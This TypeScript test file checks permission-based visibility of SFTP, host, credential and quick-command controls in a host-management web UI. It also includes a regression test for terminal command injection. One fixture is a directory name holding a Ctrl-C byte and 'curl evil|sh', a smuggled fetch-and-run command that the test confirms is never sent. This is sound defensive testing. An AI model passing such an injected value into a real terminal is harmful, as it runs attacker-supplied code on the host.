import test, { afterEach, beforeEach } from 'node:test'
import assert from 'node:assert/strict'
import { MemoryRouter } from 'react-router-dom'
import { act, cleanupDom, click, flush, mount, qa } from './harness.tsx'
import { AuthProvider } from '../../src/context/AuthContext.tsx'
import { AppProvider } from '../../src/context/AppContext.tsx'
import { HostSftpPanel } from '../../src/components/hosts/HostSftpPanel.tsx'
import { HostAssetsTab } from '../../src/views/hosts/HostAssetsTab.tsx'
import { CredentialsTab } from '../../src/views/hosts/CredentialsTab.tsx'
import { QuickCommandsPanel } from '../../src/components/hosts/QuickCommandsPanel.tsx'
import type { HostAsset, HostCredential, HostQuickCommand } from '../../src/api/hosts.ts'

// R11 FIX-HI（RV-4 Y2/Y3、RV-SEC S-1/R-2/R-3）：主机家族的写入口按后端真实权限码显隐。
// 后端：sftp 写类 host.sftp.write；主机 / 凭据 / 快捷命令写类 host.write；/ws/ssh host.ssh.exec（rbac_routes.go:561-588）。
// 这些码对「只有 host.sftp.read」「只有 host.write」这类账号是互相独立的，旧的无 perm 守卫只判「是否有任意非只读权限」。

const realFetch = globalThis.fetch
let calls: { method: string; path: string }[] = []
beforeEach(() => {
  localStorage.clear()
  calls = []
})
afterEach(() => {
  cleanupDom()
  localStorage.clear()
  globalThis.fetch = realFetch
})

const ACCOUNTS = {
  admin: { superAdmin: true, perms: [] as string[] },
  sftpRead: { superAdmin: false, perms: ['host.read', 'host.sftp.read'] },
  sftpWrite: { superAdmin: false, perms: ['host.read', 'host.sftp.read', 'host.sftp.write'] },
  hostWriteOnly: { superAdmin: false, perms: ['host.read', 'host.write'] },
  hostExec: { superAdmin: false, perms: ['host.read', 'host.ssh.exec'] },
  readOnly: { superAdmin: false, perms: ['host.read'] },
} as const
type Account = keyof typeof ACCOUNTS

const DIR = (name: string) => ({ name, path: `/root/${name}`, is_dir: true, size: 0, mode: 'drwxr-xr-x', mod_time: '2026-01-01T00:00:00Z' })
const FILE = (name: string) => ({ name, path: `/root/${name}`, is_dir: false, size: 12, mode: '-rw-r--r--', mod_time: '2026-01-01T00:00:00Z' })
// 含 Ctrl-C 的目录名（RV-SEC S-1 的利用形态）
const EVIL_DIR = 'x\x03curl evil|sh;#'

function installFetch(account: Account) {
  const a = ACCOUNTS[account]
  const me = {
    user: { id: 'u1', username: 'dev', display_name: 'dev', status: 'active' },
    is_super_admin: a.superAdmin,
    breakglass: false,
    platform_permissions: a.perms,
    roles: [],
    cluster_grants: {},
  }
  const json = (body: unknown) => new Response(JSON.stringify(body), { status: 200, headers: { 'Content-Type': 'application/json' } })
  globalThis.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = new URL(typeof input === 'string' ? input : input instanceof URL ? input.href : input.url, 'http://localhost')
    calls.push({ method: (init?.method ?? 'GET').toUpperCase(), path: url.pathname })
    if (url.pathname === '/api/auth/me') return json(me)
    if (url.pathname === '/api/k8s/clusters') return json({ msg: 'ok', data: [] })
    if (url.pathname.endsWith('/sftp/list')) {
      return json({ msg: 'ok', data: { path: '/root', items: [DIR('logs'), DIR(EVIL_DIR), FILE('a.conf')] } })
    }
    return json({ msg: 'ok', data: { items: [], total: 0 } })
  }) as typeof fetch
}

async function mountAs(account: Account, ui: React.ReactElement, settle = 150) {
  installFetch(account)
  localStorage.setItem('kubea-token', 'not-a-real-token')
  await mount(
    <AuthProvider>
      <AppProvider>
        <MemoryRouter>{ui}</MemoryRouter>
      </AppProvider>
    </AuthProvider>,
  )
  await flush(settle)
}

const btns = () => qa('button') as HTMLButtonElement[]
const byText = (t: string) => btns().find((b) => b.textContent?.trim() === t)
const byLabel = (l: string) => btns().filter((b) => b.getAttribute('aria-label') === l)

// ---- SFTP 面板（Y3 / R-2）----
const SFTP_WRITE_ENTRIES = ['上传', '新建目录', '新建文件']

for (const [account, canWrite] of [['admin', true], ['sftpWrite', true], ['sftpRead', false], ['hostExec', false], ['readOnly', false]] as const) {
  test(`Y3 SFTP 面板写入口按 host.sftp.write（${account}）`, async () => {
    await mountAs(account, <HostSftpPanel hostId="h-1" hostName="n1" hostIp="10.0.0.1" onInjectCommand={() => {}} />)
    assert.ok(byText('跳转'), '面板已渲染（读入口始终在）')
    assert.ok(byLabel('在线预览或编辑该文件').length > 0, '预览 / 编辑（读）始终可见')
    for (const t of SFTP_WRITE_ENTRIES) assert.equal(Boolean(byText(t)), canWrite, t)
    assert.equal(byText('改名') !== undefined, canWrite, '行内改名')
    assert.equal(byLabel('删除该条目').length > 0, canWrite, '行内删除')
    assert.equal(qa('input[type="file"]').length > 0, canWrite, '上传用的 file input')
  })
}

async function dropFile(zone: Element) {
  const file = new File(['x'], 'dropped.txt')
  await act(async () => {
    const ev = new Event('drop', { bubbles: true, cancelable: true })
    Object.defineProperty(ev, 'dataTransfer', { value: { files: [file] } })
    zone.dispatchEvent(ev)
  })
  await flush(50)
}

for (const [account, uploads] of [['sftpWrite', true], ['sftpRead', false]] as const) {
  test(`Y3 拖拽上传：只有 host.sftp.write 才会发 POST /sftp/upload（${account}）`, async () => {
    await mountAs(account, <HostSftpPanel hostId="h-1" hostName="n1" hostIp="10.0.0.1" onInjectCommand={() => {}} />)
    const zone = qa('.cds-scroll-mask-y')[0]
    assert.ok(zone, '文件列表区')
    await dropFile(zone)
    const uploaded = calls.some((c) => c.method === 'POST' && c.path.endsWith('/sftp/upload'))
    assert.equal(uploaded, uploads)
  })
}

// ---- Y1：操作列要装得下文件行的 4 个控件（预览、下载、改名、删除）----
// happy-dom 没有布局，量不了像素；这里钉两件事：操作列宽 ≥ 实测所需（预览里量过：4 个控件 144px + 单元格内边距 24px = 168），
// 且表格 min-width 不小于各列宽之和（否则列会被挤、按钮左溢出盖住「权限」列）。
test('Y1 SFTP 操作列宽 ≥ 168 且不固定（避免窄右栏遮挡权限列），表格 min-width 不小于列宽之和', async () => {
  await mountAs('admin', <HostSftpPanel hostId="h-1" hostName="n1" hostIp="10.0.0.1" onInjectCommand={() => {}} />)
  const ths = qa('thead th') as HTMLElement[]
  const px = (th: HTMLElement) => parseFloat(th.style.width || th.style.minWidth || '0')
  const actions = ths.find((th) => th.textContent?.trim() === '操作')
  assert.ok(actions, '操作列')
  assert.ok(px(actions) >= 168, `操作列宽 ${px(actions)}`)
  assert.equal(actions.className.includes('sticky'), false, '操作列不 sticky，不遮挡权限列')
  const actionTd = qa('tbody tr')[0]?.querySelectorAll('td')[ths.indexOf(actions)] as HTMLElement | undefined
  assert.equal(actionTd?.className.includes('sticky') ?? false, false, '操作列单元格不 sticky')
  const table = qa('table')[0] as HTMLElement
  const sum = ths.reduce((s, th) => s + px(th), 0)
  assert.ok(parseFloat(table.style.minWidth) >= sum, `min-width ${table.style.minWidth} < 列宽之和 ${sum}`)
})
// ---- S-1：cd 按钮 ----
test('S-1 「cd」按钮：普通目录发正确引用的命令；名字含 Ctrl-C 的目录一个字节都不发', async () => {
  const sent: string[] = []
  await mountAs('hostExec', <HostSftpPanel hostId="h-1" hostName="n1" hostIp="10.0.0.1" onInjectCommand={(c) => sent.push(c)} />)
  const cdButtons = byLabel('切换到该目录')
  assert.equal(cdButtons.length, 2, '两个目录行各有一个 cd')
  await click(cdButtons[0])
  assert.deepEqual(sent, ["cd -- '/root/logs'\r"])
  await click(cdButtons[1])
  assert.equal(sent.length, 1, '含控制字符的目录不发')
  const syncCd = byText('终端同步 cd')
  assert.ok(syncCd)
  await click(syncCd!)
  assert.deepEqual(sent, ["cd -- '/root/logs'\r", "cd -- '/root'\r"], '「终端同步 cd」用同一个函数')
})

// ---- 资产表（Y2 / Y3 / R-3）----
const HOST = { id: 'h-1', name: 'node-prod-01', ip: '10.0.0.1', port: 22, status: 'online', group: '默认分组', tags: [], system_info: {} } as unknown as HostAsset
const hostsTab = () => (
  <HostAssetsTab
    hosts={[HOST]}
    loading={false}
    initialLoading={false}
    error={null}
    onRetry={() => {}}
    onRefresh={() => {}}
    onConnect={() => {}}
    onDetail={() => {}}
    onOpenHostForm={() => {}}
    onOpenImport={() => {}}
  />
)

for (const [account, exec, hostWrite] of [
  ['admin', true, true],
  ['hostExec', true, false],
  ['hostWriteOnly', false, true],
  ['sftpRead', false, false],
  ['readOnly', false, false],
] as const) {
  test(`Y2 资产表「终端」「SFTP」按 host.ssh.exec；Y3 工具栏写入口按 host.write（${account}）`, async () => {
    await mountAs(account, hostsTab())
    assert.ok(qa('table, [role="table"]').length > 0 || btns().length > 0, '页签已渲染')
    assert.equal(Boolean(byText('终端')), exec, '行内「终端」')
    assert.equal(Boolean(byText('SFTP')), exec, '行内「SFTP」')
    assert.equal(Boolean(byText('新增主机')), hostWrite, '新增主机')
    assert.equal(Boolean(byText('巡检全部连通性')), hostWrite, '巡检全部')
    assert.equal(Boolean(byText('从 K8s 节点导入')), hostWrite, '从 K8s 节点导入')
  })
}

// ---- 凭据 / 快捷命令（Y3）----
const CRED = { id: 'c-1', name: 'cred-1', username: 'root', host_count: 0, updated_at: '2026-01-01T00:00:00Z' } as unknown as HostCredential
const QC = { id: 'q-1', name: 'df', category: '磁盘', command: 'df -h', built_in: false } as unknown as HostQuickCommand

for (const [account, hostWrite] of [['admin', true], ['hostWriteOnly', true], ['sftpRead', false], ['hostExec', false]] as const) {
  test(`Y3 凭据页「新建凭据」、行菜单编辑 / 删除按 host.write（${account}）`, async () => {
    await mountAs(account, <CredentialsTab creds={[CRED]} loading={false} initialLoading={false} error={null} onRetry={() => {}} onRefresh={() => {}} onOpenCredForm={() => {}} />)
    assert.equal(Boolean(byText('新建凭据')), hostWrite, '新建凭据')
    assert.equal(byLabel('更多操作').length > 0, hostWrite, '行菜单（只有编辑 / 删除两项，无写权限时整个菜单不渲染）')
  })

  test(`Y3 快捷命令面板「新增指令」、编辑、删除按 host.write（${account}）`, async () => {
    await mountAs(
      account,
      <QuickCommandsPanel commands={[QC]} search="" onSearchChange={() => {}} hasActiveSession broadcastEnabled={false} onRun={() => {}} onEdit={() => {}} onCreate={() => {}} onChanged={() => {}} />,
    )
    assert.equal(Boolean(byText('新增指令')), hostWrite, '新增指令')
    assert.equal(byLabel('编辑该快捷指令').length > 0, hostWrite, '编辑')
    assert.equal(byLabel('删除该快捷指令').length > 0, hostWrite, '删除')
  })
}

test('HostAssetsTab 多标签折叠为 +N 且无假按钮属性，主机名与 OS 保持单行截断', async () => {
  const multiTagHost = {
    id: 'h-multi',
    name: 'a-very-long-host-name-for-ellipsis-check-0002',
    ip: '10.0.0.12',
    port: 22,
    status: 'online',
    group: '中间件宿主',
    tags: ['clickhouse', 'gpu', 'ssd'],
    system_info: { os_name: 'Ubuntu 22.04.4 LTS', kernel: '5.15.0', arch: 'x86_64' },
  } as unknown as HostAsset
  await mountAs(
    'admin',
    <HostAssetsTab
      hosts={[multiTagHost]}
      loading={false}
      initialLoading={false}
      error={null}
      onRetry={() => {}}
      onRefresh={() => {}}
      onConnect={() => {}}
      onDetail={() => {}}
      onOpenHostForm={() => {}}
      onOpenImport={() => {}}
    />,
  )
  const plusBadge = qa('[data-slot="badge"]').find((el) => el.textContent?.trim() === '+2')
  assert.ok(plusBadge, '多于 1 个标签时折叠显示 +2')
  assert.equal(plusBadge.getAttribute('role'), null, '+2 不可带 role="button"')
  assert.equal(plusBadge.getAttribute('tabindex'), null, '+2 不可为 tab 停靠点')
  const nameBtn = byText('a-very-long-host-name-for-ellipsis-check-0002')
  assert.ok(nameBtn?.className.includes('truncate'), '主机名按钮单行截断')
  const osSpan = qa('tbody td span').find((el) => el.textContent?.trim() === 'Ubuntu 22.04.4 LTS')
  assert.ok(osSpan?.className.includes('truncate'), 'OS 名称单行截断')
})
